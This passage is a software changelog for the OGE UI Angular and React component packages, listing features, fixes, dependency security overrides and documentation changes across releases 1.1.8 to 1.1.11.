# Changelog

Notable changes to the OGE UI packages. Versions are tagged per package
(`grid@0.8.0`, `core@0.8.0`, …); entries below group them by release wave.
Maintained by hand: `nx release` disables its workspace changelog when projects
are versioned independently, which is the case here.

## 1.1.11 — 2026-12-10

### BPMN — flowchart profile and export branding

- `@oge-ui/bpmn`, `@oge-ui/react-bpmn`, `@oge-ui/bpmn-engine`: a
  `profile: 'flowchart'` editor mode for algorithm charts and swimlane
  process maps. Start/end, process, decision, data input, document, manual
  operation, junction and note shapes sit on real BPMN elements with an
  `oge:shape` attribute, so files stay valid BPMN.
- Edges take solid, dashed or dotted line styles and an adjustable label
  position. Pool lanes take a background colour; vertical phase columns can
  be added, renamed, resized, reordered and deleted with the pointer or the
  keyboard (Shift/Alt+Arrow, F2).
- An automatic legend of the shapes and line styles in use, shown on the
  canvas and in exports.
- Stored in `oge:` extension elements through `liftFlowchart` /
  `lowerFlowchart`; diagrams without flowchart data serialize as before.
  New commands (`setFlowShapeCommand`, `setEdgeStyleCommand`, phase and
  legend commands), properties-panel controls, `OGE_FLOWCHART_LINT_RULES`
  and an optional `messages.flowchart` block.
- `exportSvg(options?)` / `exportPng(options?)` accept `title`,
  `logoUrl`, `logoHeight`, `padding` and `legend`: a header band with the
  company logo (`data:` or http(s) only; fetched with an 8 s timeout and a
  2 MiB cap) and title.
- Shape changes keep extension elements and drop properties that do not fit
  the new element type; `canSetFlowShape` refuses a start terminator with
  incoming flows, an end terminator with outgoing flows, and a non-activity
  shape while boundary events are attached. Imported phase columns with
  unknown pools or clashing ids are dropped.

### Pricing

- The Buy buttons on the pricing page open the Polar checkout for OGE UI Pro.

### Docs site

- The archived 0.13 docs are removed from the version menu; with one version
  left the header shows a plain version label.

### Security

- Overrides for dompurify 3.5.1, ws 8.23.2, terser 5.51.4 and css-what 8.1.0.
  The remaining minimatch, glob and unzipper advisories come in through
  development tooling or exceljs paths that are not used, and are
  allowlisted until 2026-12-31.

## 1.1.10 — 2026-12-01

### Fixes

- Context menu (`@oge-ui/overlay` `[ogeContextMenu]`, `@oge-ui/react-overlay`
  `OgeContextMenu`): a right-click in Chromium opens the menu at the pointer
  again. Chromium reports `detail: 0` for a mouse `contextmenu`, which read as
  a keyboard request and anchored the menu below the target; the pointer is
  now told apart by `button` and `pointerType` (`ogeContextMenuPoint` in
  `@oge-ui/behavior`), and Shift+F10 / the menu key still anchor to the
  target.
- Context menu: a click on the target area while the menu is open closes it.
  `OgeAnchoredPanelCore` gained `closeOnAnchorPointerDown` (default `false`)
  for panels whose anchor is an area rather than a toggle button.
- Diff viewer (`@oge-ui/layout`): line numbers on inserted and deleted lines
  use the text colour, so they meet 4.5:1 contrast.

### Tooling

- Angular 22.3, Nx 24.0.6 and `@types/react` 19.3 in the workspace; the
  lockfile takes cross-spawn 7.1.2 for GHSA-ghv9-86vm-4v8m (dev dependency
  only).

## 1.1.9 — 2026-11-14

### Discoverability — package metadata and docs

- `@oge-ui/grid`, `@oge-ui/react-grid` and `oge-ui`: the npm description and
  the README now open with what the MIT grid includes — row grouping, Excel
  and PDF export, cell range selection, master-detail and server-side data —
  and link the live demos, the benchmarks and the migration guides. The
  description of the React grid names its Excel and PDF export; the README of
  the Angular grid states the supported Angular floor (21.2).
- `@oge-ui/mcp`: the manifest carries `mcpName` (`io.github.oge-ui/mcp`) and
  the build writes the `server.json` the official MCP registry reads, from
  the manifest — the file is not part of the npm tarball.
- A root `context7.json` scopes Context7 to the package READMEs and gives
  coding agents the usage rules of the suite.
- Docs site: the Data Grid page title and description, the home page copy and
  the default description lead with the same statement; the default
  description no longer lists the commercial pivot grid as free.
- Root README: a license table of what the MIT grid includes and a "Try it
  before you install" section (StackBlitz, benchmarks, migration guides,
  example apps) replace the price comparison table; the compatibility table
  shows Angular 21.2 – 23.

## 1.1.8 — 2026-11-13

### Notification center — `@oge-ui/overlay`, `@oge-ui/react-overlay`

- New `oge-notification-center` / `<OgeNotificationCenter>`: a bell with the
  unread count that opens a panel of notifications.
  - Newest first, sectioned by day (Today / Yesterday / Earlier), by the
    items' `group` or in one list, with an All / Unread switch.
  - Read / unread and dismiss per item and mark all as read write a new
    `items` array (`readChange` and `dismissed` tell the server).
  - The list is a WAI-ARIA feed: Page Down / Page Up move between the
    articles, `aria-busy` while more load, and scrolling to the end (or the
    Load more button) emits `loadMore` while `hasMore` is set.
  - Relative times (`Intl.RelativeTimeFormat`); new unread notifications are
    announced politely and the bell's name says how many are unread.
- The model is in `@oge-ui/behavior` (`ogeNotificationSections`,
  `ogeUnreadCount`, `ogeRelativeTime`, …); the `notifications*` overlay
  messages are translated in every `@oge-ui/locales` pack.

### Diff viewer — `@oge-ui/layout/diff-viewer`, `@oge-ui/react-layout`

- New `oge-diff-viewer` / `<OgeDiffViewer>`: compares two texts or two JSON
  documents, side by side or inline.
  - A Myers line diff, with the changed words highlighted inside changed
    lines; unchanged runs fold to `context` lines and open on a click;
    whitespace or case can be ignored.
  - JSON is compared as canonical, key-sorted text (key order is never a
    change), and `diff().changes` lists the changed paths.
  - The toolbar counts the added and removed lines, switches the layout and
    steps through the changes, announced politely; every changed line says
    "Added" or "Removed" to a screen reader.
- The diff engine is in `@oge-ui/behavior` (`ogeDiffModel`, `ogeDiffLines`,
  `ogeDiffWords`, `ogeJsonChanges`, …); messages are translated in every
  `@oge-ui/locales` pack (`layout.diffViewer`).

### Barcodes — `@oge-ui/layout/barcode`, `@oge-ui/react-layout`

- New `oge-barcode` / `<OgeBarcode>`: QR codes, Code 128 and EAN-13 as crisp
  SVG, from the suite's own encoders (no dependency, no canvas).
  - QR: numeric, alphanumeric and UTF-8 byte modes, levels L / M / Q / H,
    versions 1–40 (the smallest that fits), the lowest-penalty mask. Checked
    against an independent reader across modes, levels, masks and sizes.
  - Code 128 switches to set C for runs of digits; EAN-13 adds or verifies
    its check digit. A value a symbology cannot hold shows a message.
  - Each symbol is an `img` named by its value; `toSvg()` and `download()`
    hand it out as a standalone SVG file.
- New `oge-barcode-scanner` / `<OgeBarcodeScanner>`: reads barcodes from the
  camera (a frame every `interval` ms, repeats counted once) or from an image
  file. It uses the browser's `BarcodeDetector`, or a `decoder` you pass where
  there is none. A polite status line reports reads, a missing reader, a
  refused camera.
- The encoders and the scanner core are in `@oge-ui/behavior`
  (`ogeEncodeBarcode`, `ogeEncodeQr`, `ogeBarcodeSvg`,
  `OgeBarcodeScannerCore`, …); messages are translated in every
  `@oge-ui/locales` pack (`layout.barcode`).

### Spreadsheet shapes — `@oge-ui/spreadsheet`, `@oge-ui/react-spreadsheet`, `@oge-ui/spreadsheet-engine`

- Shapes, connectors, groups and text boxes now draw over the cells — a
  sheet built as a flowchart or a diagram previews as Excel shows it. Before,
  they were kept for saving and reported as `drawing-not-shown`.
  - The workbook's drawings are read with the presentation reader's DrawingML
    support (theme fills and lines, gradients, patterns, shadows, text with
    its wrapping and alignment, rotation and flips), the workbook theme standing
    in for a slide master.
  - Pictures, charts and shapes keep the drawing's stacking order.
  - A hidden list reads each shape's alt text, or its text, to assistive tech
    (`shapeListLabel`, translated in every `@oge-ui/locales` pack).
- Arrowheads (`headEnd` / `tailEnd`: triangle, stealth, diamond, oval, open),
  for slides too.
- Eighteen more flowchart presets (document, multidocument, manual input,
  punched card and tape, summing junction, or, collate, sort, extract, merge,
  stored data, delay, sequential, direct-access and magnetic-disk storage,
  internal storage, display) and the `bentConnector4/5` and `curvedConnector2`
  connectors, checked against Excel's own picture of them.
- Fix: a quarter-turned connector's box is the turned one its anchor spans.

### Tour — `@oge-ui/overlay`, `@oge-ui/react-overlay`

- New `oge-tour` / `<OgeTour>`: a guided tour, one card per step.
  - Each step dims the page, cuts a spotlight around its target (a selector,
    an element or a function), scrolls it into view and places the card
    beside it, flipping to fit; a step without a target centers the card.
  - The card is a modal dialog named by the step's title, with a step
    counter, Back, Next / Done and Skip. → / ← move between steps (mirrored
    in RTL), Escape skips, focus returns where it was; `closed` reports
    `done`, `skip`, `escape`, `backdrop` or `api`.
  - Under `prefers-reduced-motion` the spotlight jumps instead of gliding and
    scrolling is instant.
- Geometry helpers in `@oge-ui/behavior` (`ogeTourSpotlight`,
  `ogeTourCardPosition`, `ogeTourResolveTarget`, …); six new overlay messages
  are translated in every `@oge-ui/locales` pack.

### Command palette — `@oge-ui/overlay`, `@oge-ui/react-overlay`

- New `oge-command-palette` / `<OgeCommandPalette>`: a modal search box over
  every action of an app, toggled by a global hotkey (`Mod+K` by default —
  ⌘K on Apple platforms, Ctrl+K elsewhere) or from code.
  - Fuzzy matching, accent- and case-insensitive: prefixes and word starts
    first, then contiguous and scattered hits; keywords and descriptions find
    commands too. Matches keep their groups and are highlighted.
  - Recent commands above an empty query (`recent` is two-way, so it can be
    persisted), shortcuts shown as `kbd`, icons, disabled commands, and
    `keepOpen` for repeatable commands.
  - An APG combobox over a listbox inside the shared modal shell (focus trap,
    scroll lock, Escape, backdrop, focus restore), with a polite result
    count.
- The matcher and helpers are in `@oge-ui/behavior` (`ogeFuzzyMatch`,
  `ogeCommandPaletteSections`, `ogeMatchesShortcut`, `ogeFormatShortcut`, …);
  five new overlay messages are translated in every `@oge-ui/locales` pack.

### Image viewer — `@oge-ui/layout/image-viewer`, `@oge-ui/react-layout`

- New `oge-image-viewer` / `<OgeImageViewer>`: a gallery with a toolbar,
  thumbnails and captions.
  - Zoom with the buttons, the wheel, a double click (fit ↔ 2×) or a
    two-finger pinch, always around the pointer; `maxZoom` caps it.
  - Drag to pan while zoomed, clamped to the stage; quarter-turn rotation;
    full screen through the Fullscreen API, kept in sync on Esc.
  - A full keyboard map (arrows, Home / End, `+` / `-`, `0`, `R`, `F`) and a
    polite live region that announces each image by its `alt` text.
- The state machine is `OgeImageViewerCore` in `@oge-ui/behavior`; messages are
  translated in every `@oge-ui/locales` pack (`layout.imageViewer`).

### Exports on the server — `@oge-ui/grid`, `@oge-ui/react-grid`, `@oge-ui/server`

- The grid's `exportOnServer(format, handler, fileName?, { scope })` and
  `getExportRequest()` (both layers) hand large exports to the server.
  - The request is the view's filter, search and sort plus its visible field
    columns (and the selected keys if needed), with no accessors and no page.
  - The handler returns a URL (the browser downloads the server's stream), a
    `Response` or a `Blob`.
  - A `Response` is piped straight to disk where the File System Access API
    exists (`ogeSaveExport`).
- `@oge-ui/server` answers it:
  - `ogeParseExportRequest` checks the request against the schema.
  - `ogeSqlRows` reads the rows in keyed batches.
  - `ogeExportResponse` streams the file. `ogeXlsxStream` writes a real
    `.xlsx` (bold frozen header, autofilter, typed numbers, booleans and
    time-zone dates) and `ogeCsvChunks` writes a formula-guarded CSV, both
    without dependencies (`CompressionStream`). The file is never held in
    memory.
- Fix: the import wizard and file manager stylesheets no longer give shared
  tokens a fallback value.

### Figma plugin and token sync

- The OGE UI Figma plugin (download it from `/getting-started/tokens#figma`)
  imports `tokens.json` as the "OGE UI" variable collection: Light, Dark and
  High contrast modes, with colours as colours, sizes and durations as
  numbers, and aliases kept. Picker scopes are set, and the Web code syntax is
  `var(--oge-…)`, which Dev Mode shows.
- **Export CSS** writes the edited collection back as a theme of `--oge-*`
  overrides, optionally only the values a designer changed. It works on every
  Figma plan and needs no network access.
- `tools/figma-tokens` holds the converter (`ogeTokensToFigma`,
  `ogeFigmaToCss`), the plugin source and a deterministic build.
  `docs-tools:llms` rebuilds the plugin with the tokens, and `llms-check`
  fails when it is stale.

### Benchmarks, and a faster React grid — `@oge-ui/react-grid`, `@oge-ui/react-tree-list`

- New page `/benchmarks` shows the data grid's measured performance on 100 000
  rows in Angular and React: first render, filtering, sorting and scroll frame
  rate. The numbers are the committed output of `tools/benchmarks/grid-bench.mjs`
  (Playwright, production build, median of fresh-browser runs), which anyone
  can rerun.
- The React grid and tree list now recompute a derived value only when
  something it read changed. Before, every scroll event invalidated all of
  them, rebuilding the row offsets of every row on each frame. A render the
  grid triggers itself, with the same props, no longer invalidates anything.
  On 100 000 rows, scrolling went from 26 to 60 frames per second with no
  frames over 50 ms; first render and sorting also got faster.

### File manager — `@oge-ui/upload/file-manager`, `@oge-ui/react-upload/file-manager`, `@oge-ui/behavior`

- `<oge-file-manager>` / `<OgeFileManager>`: a file manager over any storage.
  - Navigation: a folder tree loaded folder by folder (APG tree keyboard), a
    path, and back / forward / up.
  - Viewing: the open folder as a list (name, size and modified columns,
    sortable, folders first, natural order) or as a grid, plus search in the
    folder.
  - Selection follows the listbox pattern with Ctrl and Shift.
  - Editing: inline rename (F2) with name checks, new folders, and delete
    after a cancelable `deleting` event whose `wait()` holds it for a dialog.
  - Drag items onto a folder in the list, the tree or the path to move them;
    drop files from the desktop to upload them.
  - A context menu per target, and live-region announcements.
- Everything goes through an `OgeFileProvider`: `list` plus the optional
  `createFolder`, `rename`, `delete`, `move` and `upload`. A missing
  operation hides its command. `ogeMemoryFileProvider` keeps files in memory.
- Each layer ships it as its own entry point, so apps that only upload do not
  load it. Its text lives under `messages.fileManager` of the upload config and
  in the `upload.fileManager` slice of all 11 locale packs.
- New page `/components/upload/file-manager`.

### Server adapters — new `@oge-ui/server` (npm) and `Oge.Data` (NuGet)

- `@oge-ui/server` (MIT, Node): answers grid requests on your server.
  - `ogeParseLoadOptions` checks an untrusted request against a field
    allowlist with bounded sizes; anything else is a 400 `OgeServerError`.
  - `ogeSqlLoad` / `ogeSqlDistinct` build parameterized SQL for PostgreSQL,
    MySQL / MariaDB, SQLite and SQL Server and shape the `LoadResult`. They
    cover filter, search, sort with a stable key, paging, first-level groups
    (calendar and number buckets), summaries and header-filter values.
  - No database driver is bundled: you pass a function that runs one statement.
- `Oge.Data` (MIT, .NET 8): the same contract over any `IQueryable`.
  `OgeLoadAsync`, `ApplyOgeFilter`, `ApplyOgeSort` and `OgeDistinctAsync`
  build expression trees, so Entity Framework Core translates the whole
  request to SQL.
- Both run the published filter contract vectors in their tests: `@oge-ui/server`
  against SQLite, `Oge.Data` against LINQ to Objects and EF Core on SQLite.
- New guide `/guides/server-adapters`.

### Import wizard — `@oge-ui/spreadsheet/import`, `@oge-ui/react-spreadsheet/import`, `@oge-ui/spreadsheet-engine/import`

- `<oge-import-wizard>` / `<OgeImportWizard>` takes a file through four steps:
  choose a CSV, TSV or Excel file, match its columns to your `fields`, review
  every row with its problems, and import. `(imported)` / `onImported`
  receives the valid records, every row with its problems and the skipped
  count. Files are read in the browser and nothing is uploaded.
- Columns match automatically by field key, label or alias, ignoring case,
  accents and punctuation. Each field converts its cells as `text`, `number`,
  `date` or `boolean`, and can be `required` or add its own `validate`.
  `parse` sets the decimal separator, the date order and extra yes / no words.
- CSV parsing follows RFC 4180 and detects the delimiter. Encoding is UTF-8,
  with a fallback to Windows-1252. Excel cells keep their types, so a
  date-formatted number arrives as a `Date`.
- Headless helpers for server jobs: `ogeReadImportFile`, `ogeParseCsv`,
  `ogeAutoMapColumns`, `ogeConvertImportValue`, `ogeValidateImportRows`.
- `@oge-ui/locales`: an `importWizard` slice in all 11 packs.
- New page `/components/spreadsheet/import`.

### PDF viewer — `@oge-ui/spreadsheet/pdf`, `@oge-ui/react-spreadsheet/pdf`, `@oge-ui/spreadsheet-engine/pdf`

- `<oge-pdf-viewer>` / `<OgePdfViewer>` over pdf.js: pages are drawn as they
  come near the viewport, sharp on high-DPI screens, and carry pdf.js's text
  layer for selection and screen readers. There are page thumbnails, find in
  document (case- and accent-insensitive) with highlights and Enter /
  Shift+Enter, zoom by steps (Ctrl + / − / 0) or to the width or the page, and
  printing at print resolution.
- Two-way `pageIndex`, `zoom` and `showThumbnails`, plus `toolbar`, `messages`,
  `loaded` and `loadError` (React: callbacks and a `ref` handle with `print()` /
  `search()`).
- `pdfjs-dist` is an optional peer dependency, loaded on first use. Set the
  worker URL with `provideOgePdfViewerConfig({ workerSrc })` (React:
  `<OgePdfViewerConfigProvider>`). Fonts are never evaluated as code.
- `@oge-ui/locales`: a `pdfViewer` slice in all 11 packs.
- New page `/components/spreadsheet/pdf`.

### Time zones for date editors and grid date columns — `@oge-ui/inputs`, `@oge-ui/grid`, React twins

- `timeZone` on DateBox and Calendar (both layers): the value stays an instant;
  the field, the calendar, Today / Now, `min` / `max` and every pick use that
  zone's wall clock. `timeZone="UTC"` keeps date-only values stored as UTC
  midnight on their day in every browser.
- `timeZone` on the grid and on date columns: cell text, value lists and the date
  tree, the filter row, quick dates, condition filters, cell editors, CSV / PDF
  text and typed Excel dates follow the zone; day filters become the zone's
  midnights (23 or 25 hours apart on DST days). Group intervals still follow the
  data source.
- `@oge-ui/behavior`: `ogeZonedWall`, zone-aware `dateFilterExpr`,
  `dateRangeFilterExpr`, `ogeDatePresetExpr`, `headerConditionExpr`,
  `parseHeaderConditionExpr`, `groupHeaderValuesByDate` and
  `ogeCompileColumnFormat`; re-exports `ogeToWallClock` / `ogeFromWallClock`.
- New guide `/guides/dates-and-time-zones` and a "Time zones" demo on the date box
  pages.

### Migration codemod and guides — every package

- `ng generate @oge-ui/<package>:migrate-primeng [--path]`: rewrites `p-button`,
  `p-dialog`, `p-tree` and `pTooltip` in templates (files and inline `template:`
  strings), swaps the PrimeNG modules for OGE standalone imports and `MenuItem`
  for `OgePrimeMenuItem`; leaves `TODO(oge-migrate)` notes — and a summary — where
  a person must decide (table columns, defaults that differ, bound style flags).
- New guides: `/guides/migrate-from-material`, `/guides/migrate-from-ag-grid`,
  `/guides/migrate-from-devextreme`, next to the PrimeNG one (which now documents
  the codemod).

### Dark mode under your own switch, PrimeNG migration — `@oge-ui/core`, `@oge-ui/behavior`, `@oge-ui/overlay`, `@oge-ui/react-overlay`

- `@oge-ui/core/themes/dark-class.css`: the dark palette under `.dark` (Tailwind
  v4's class strategy) and `[data-theme='dark']`; import it after the Tailwind
  bridge. `@oge-ui/core/themes/dark.scss`: `theme($selector)` emits it under any
  selector, `tokens` gives the bare declarations. Both are generated from
  `dark.css` (`tools/themes/gen-dark-variants.mjs`) and a test fails on a stale
  copy. The Tailwind bridge, the styling guide and the AI docs describe the setup.
- `ogeFromPrimeMenuItems()` converts PrimeNG `MenuItem` arrays to `OgeMenuItem`
  (label, command, icon class, routerLink with query and fragment, styleClass,
  title / tooltip, submenus); `ogePrimeRouterLinkUrl()` builds the link. Exported
  from `@oge-ui/behavior`, `@oge-ui/overlay` and `@oge-ui/react-overlay`; no
  PrimeNG dependency.
- New guide `/guides/migrate-from-primeng`: the component map, the defaults that
  differ (modal, backdrop click, drag and resize, scroll lock, toast lifetime and
  position, tooltip side and delay, text filter operator), buttons, confirm and
  toasts, trees and dark mode.

### Component hardening — buttons, menus, modal, confirm, tree view (both layers)

- Button: `stylingMode: 'link'`, `shape: 'pill'`, `fluid`, `loadingText` (the label
  while `loading`), `iconClass` (an icon-font glyph without projected markup) and
  `pressed` — a host-controlled pressed state that renders `aria-pressed` and never
  flips on click. New `OgeButtonShape` type.
- `OgeMenuItem`: `visible: false` leaves a row out at any depth (stranded separators
  go with it; event indexes count the rows shown) and `cssClass` styles one row —
  in every menu built on the menu list, the menubar's bar items included. `hint`
  and `severity: 'danger'` already cover the tooltip and the destructive look.
  Shared `ogeShownMenuItems` in `@oge-ui/behavior`.
- Modal: `loading` (spinner veil and `aria-busy` while closes still work — `busy`
  keeps blocking them), `closeBlocked` / `onCloseBlocked` with
  `{ reason, blockedBy: 'busy' | 'closing' | 'guard' }`, and `autoFocus: false`
  (focus the panel, no control). Escape with a hidden ✕ was already configurable
  through `closeOnEscape`; the docs now say so.
- `confirm()`: `details` (a text or a bullet list), `typeToConfirm` (an exact text
  to type, labelled by the new `dialogTypeToConfirm` message in all 11 locale
  packs), `acknowledgeLabel` (a checkbox) and `canAccept(state)`; the primary
  button stays disabled until every gate passes. Shared `ogeConfirmAccepts` and
  `ogeDialogDescribedBy`.
- Tree view: `allowDropBetween` (`false` = drops into nodes only, for sorted
  trees; the keyboard twin follows it), cancelable `itemDragStarting` /
  `onItemDragStarting` (pointer and Ctrl+X) and `itemDragOver` /
  `onItemDragOver` (once per drop spot).

### Display values, locale sorting, versioned state, rows dragged out — `@oge-ui/core`, `@oge-ui/grid`, `@oge-ui/react-grid`

- Display values: the global search also matches a static lookup column's labels,
  and a lookup's value list is ordered by label. New column options
  `calculateFilterValue` (the value a column filters, lists and searches by on
  the client) and `filterField` (the field its filters and `distinct()` request
  go to the server under; the state keeps `field`).
- `sorting: { locale, compare }`: text sorts under a collator for its own locale,
  apart from the formatting `locale` and defaulting to it — `'tr'` sorts `ı`
  before `i` and treats `I` as the capital of `ı`; `compare` replaces the
  comparison of non-null values. Applies to rows the grid sorts itself and to
  value lists.
- `stateMigrations`: one upgrade step per change of a stored state's format.
  Snapshots record a `version`; a restored state, an `applyState()` argument or a
  saved view runs the steps it missed. A failing step keeps the column layout.
- `rowDragExternal`: drags rows out with the browser's drag and drop — as TSV
  (`text/plain`) and JSON (`application/json`, `application/x-oge-grid-rows+json`),
  the whole selection when the grabbed row is selected. `rowDragStart` /
  `onRowDragStart` gets `dataTransfer` and `rows`.
- `@oge-ui/core`: `ogeValueComparer`, `ogeCollator`, `ogeRemapFilterFields`,
  `ogeMigrateState`, `ogeStateVersion`; `ArrayDataSource` options `filterValues`,
  `searchValues`, `locale` and `compare`; `createFilterPredicate` and
  `applyFilter` take per-field accessors; `GridStateSnapshot.version`.
- Performance: the filter compiler prepares date bounds and folded needles once,
  `foldText` skips Unicode normalization for ASCII text, and a search formats each
  distinct date once — a search over 10 000 rows went from about 60 ms to 20 ms.
  Measurements are on the filter contract guide.
- Excel, CSV and PDF exports already apply every active filter and the search
  text; now covered by tests in both layers.

### Filter tools — `@oge-ui/grid`, `@oge-ui/react-grid`

- `headerFilter: { auto: true }` puts the value list only on columns whose values
  repeat — at least 8 rows, at most 25 distinct values, each appearing more than
  twice on average — judged on an in-memory source. A column's own `headerFilter`
  (`true` / `false`) overrides it.
- `dateFilterPresets`: quick ranges on top of a date column's header menu (today,
  yesterday, this week from the locale's first day, this month, the last 30 days,
  this year), written as whole-day ranges.
- `filterApplyMode: 'manual'` holds filter and search edits until Apply filters
  (or `applyFilters()`); a status note says when edits are pending and nothing
  loads before.
- `savedViews`: a Views toolbar button to save, open and delete named states,
  stored under `oge-grid-views:<stateKey>` through the state storage; also
  `saveCurrentView()`, `openView()`, `deleteView()` and `savedViewList()`.
- Custom filter-row cells: `*ogeFilterCellTemplate` (Angular) / `renderFilterCell`
  (React) with `{ value, setValue(value, operator?), operator, column }`.
- `filterRange: { min, max, step? }` turns a number column's filter cell into a
  two-handle range slider filtering with `between`.
- Shared in `@oge-ui/behavior`: `ogeAutoListFields`, `ogeDatePresetRange`,
  `ogeFilterCellExpr`, `ogeFilterRangeExpr`, `OgeSavedViewsCore`, and the filter
  state's `setApplyMode` / `applyPending` / `pending`. New grid messages in every
  locale pack.

### Column summaries, filter chips and value lists — `@oge-ui/grid`, `@oge-ui/react-grid`

- `summaryMenu`: a "Summary" submenu in the header context menu — Count for every
  column, Sum / Avg / Min / Max for numbers, None, or the column default. The pick
  replaces the column's `totalSummary`, persists in the grid state (new
  `GridStateSnapshot.summaries`, validated by `sanitizeGridStateSnapshot`) and
  travels as `LoadOptions.totalSummary`, so a server computes it over the whole
  filtered set; `LoadResult.summary` is what the total row shows (documented and
  now covered by tests in both layers).
- `filterChips`: a chip bar above the grid with one removable chip per filter that
  narrows the rows — filter-row cells, header condition menus, value lists, the
  builder and the search text — reading "Column · operator · value", plus Clear
  all. Shared as `ogeGridFilterChips` / `ogeFilterChipText` in `@oge-ui/behavior`.
- Value lists show one "(Blank)" item for null, empty and whitespace-only values;
  checking it filters with `isblank` (`isnull` on typed columns), so boolean columns
  filter yes / no / blank. A list cut at `valueLimit` now says so
  (`headerFilterTruncated`); the grid asks `distinct()` for `take: valueLimit + 1`.
- **Fix:** `clearFilters()` (and a removed chip) left the old text in the filter-row
  editors and the search box; they are emptied now.
- New grid messages `summaryMenu`, `summaryNone`, `summaryDefault`,
  `filterChipsLabel`, `clearAllFilters`, `removeFilter`, `searchChip`,
  `builderChip` and `headerFilterTruncated`, translated in every locale pack.

### Simple table — `@oge-ui/layout`, `@oge-ui/react-layout`

- New `oge-simple-table` / `<OgeSimpleTable>`: a native `<table>` for small lists
  whose rows you write yourself (`ng-template ogeSimpleTableRow` /
  `renderRow`), with header cells that keep their alignment with your cells
  (`columns[i].cellClass`), optional `[ogeSimpleTableHeader]` /
  `[ogeSimpleTableFooter]` / `[ogeSimpleTableEmpty]` slots, previous / next
  paging and `compact` rows. `[ogeSimpleTableRowOf]` types the row context under
  `strictTemplates` (`ngTemplateContextGuard`). No dependency on the grid; no
  sorting, filtering or selection by design. Secondary entry
  `@oge-ui/layout/simple-table`, `provideOgeSimpleTableConfig()` /
  `OgeSimpleTableConfigProvider`, messages in every locale pack
  (`layout.simpleTable`) and component tokens `--oge-simple-table-*`.

### Locale slices per family — `oge-ui`, `@oge-ui/react`

- `provideOgeGridLocale`, `provideOgeInputsLocale`, `provideOgeButtonsLocale`,
  `provideOgeOverlayLocale`, `provideOgeTabsLocale`, `provideOgeFormsLocale`,
  `provideOgeUploadLocale`, `provideOgeEditorLocale`, `provideOgeLayoutLocale`
  and `provideOgeNavigationLocale` apply a pack to one family; React has the
  matching `<Oge…LocaleProvider>` components. `provideOgeLocale` /
  `<OgeLocaleProvider>` are now these slices combined. An app that ships the grid
  alone pays about 6 kB gzip for its translations instead of 16 kB for every
  family's catalog.

### Tree-shaking — every package

- **Fix:** importing one React component bundled its whole family — top-level
  `forwardRef` / `memo` / `createContext` calls were not marked pure. Every React
  package build now annotates them: `<OgeSimpleTable>` alone went from 110 kB to
  22 kB gzip, `<OgeModal>` and `<OgeButton>` likewise shed their siblings.
- **Fix:** `@oge-ui/behavior` kept about 8 kB gzip of unrelated defaults in every
  bundle (module-level property reads, `Object.freeze`, a static class field,
  ES2017 spread helpers); one helper now costs about 1 kB. The engine packages
  build for ES2022, the baseline of the supported Angular and React versions.
- New CI and release gate `tree-shake-check`: esbuild (through Angular's own
  optimizer for Angular packages) and Rolldown bundle one-line imports from the
  built packages and fail when a sibling component survives or a bundle passes
  its ceiling. It also settles two open questions: the single-entry overlay and
  navigation families already tree-shake per component, and the license API
  alone pulls about 3 kB of `@oge-ui/core`.

### Filter contract — `@oge-ui/core`, both grid render layers

- A published contract for every `FilterExpr` operator — meaning, blank cells and
  reference SQL — in `OGE_FILTER_OPERATORS` and the new **Filter contract** guide,
  with test vectors shipped as `@oge-ui/core/filter-vectors.json` so a server can
  prove it returns the rows the in-memory engine does. The evaluator runs the
  same vectors on every build.
- New operators `notin`, `isblank` and `isnotblank` (blank = null, undefined or
  whitespace-only text); `ogeFilterOperatorTakesValue` / `ogeFilterOperatorArity`
  replace hand-written "is it a null check" tests. `in` / `notin` look values up
  in a set compiled once per filter.
- **Behaviour changes:** "Is blank" in the filter menus and builder now matches
  empty and whitespace-only text — text columns send `isblank`, number, date and
  boolean columns still send `isnull` (custom server translations should accept
  the three new operators). "Not on that day" keeps rows without a date and is
  sent as `lt` / `ge` / `isnull` instead of a `not` a SQL or OData server would
  evaluate to unknown. `between` no longer matches null cells when both ends are
  open. `buildODataQuery` spells out the null branch of `notcontains` and
  `notin`, and an open `between` end is no longer sent as `eq null`.
- The filter panel quotes list values one by one (`'Kaya, Mehmet', 'Ali'`), and
  `ArrayDataSource.distinct()` lists equal dates held in different `Date`
  objects once.

### Header filter value lists — `@oge-ui/grid`, `@oge-ui/react-grid`

- The value list cascades like Excel's: it is taken under every other active
  filter and the global search text, never the column's own selection.
- `distinct(field, options)` receives `DistinctOptions`: `filter`, `searchText`,
  `search` (the popup's typed text), `take` and an abort `signal`. A server source
  is asked once per opening and again 250 ms after typing stops; each request
  aborts the previous one and a late answer never replaces a newer one. In-memory
  sources keep searching in the browser.

### Development warnings get codes — every family

- Every development warning now reads `[OGE####] … — https://www.ogeui.com/guides/dev-warnings#oge####`,
  and the new **Development warnings** guide explains each code (cause and fix).
  `ogeDevWarn`, `ogeIsDevMode` and the `OGE_DEV_WARNINGS` registry are public in
  `@oge-ui/core` (and re-exported by `@oge-ui/behavior`).
- **Behaviour change:** warnings follow one rule in both render layers — Angular's
  `ngDevMode`, otherwise `NODE_ENV` `development` or `test`. A few that used to
  print in production (an anchored panel that never rendered, PDF text the
  built-in fonts cannot draw, deprecated message keys in non-Angular apps) are
  now development-only; React tests (`NODE_ENV=test`) now see the warnings too.

### Docs — policies for machine readers

- `llms-full.txt` gains a **Policies** section generated from the pages that
  publish them: the support matrix and deprecations, the security reporting
  process, the WCAG 2.2 conformance summary (and every criterion that is not
  fully supported), the development warning codes, locale coverage and each
  package's gzip size.
- The support matrix now lists **Angular 21.2 – 23** (it said 22 – 23 although
  the packages accept `>=21.2.0`), and `SECURITY.md`'s support table is
  generated from the same data, so the three copies cannot drift.

### Popover — one panel for many triggers (`@oge-ui/overlay`, `@oge-ui/react-overlay`)

- `show(target)` and `toggle(target)` take an event or an element and anchor the
  panel there — `(click)="menu.show($event)"` from any number of column headers.
  An open popover given another target moves instead of closing; focus returns to
  the target it was shown for.
- `closeOnFocusOut` (default `true`) for panels hosting editors whose popups take
  focus elsewhere, and `padding: 'none' | 'sm' | 'md'`.
- Angular `<ng-template ogePopoverContent>`: a body created only while open —
  projected content was instantiated with the host even while closed.

### Tag box summaries — `@oge-ui/inputs`, `@oge-ui/react-inputs`

- `displayMode: 'chips' | 'text' | 'count'` and `countThreshold`: a comma line or
  a localized "3 selected" for narrow places such as filter cells, read by screen
  readers through `aria-describedby`. New `selectedCount` message (ICU plural) in
  every locale pack; the tree select's `count` mode uses it instead of a bare
  number.

### Shared Escape stack — every overlay family

- `claimOverlayEscape(event, surface)` (and `isOverlayEscapeClaimed`) make one key
  press close exactly one layer. **Fix:** an application overlay whose Escape
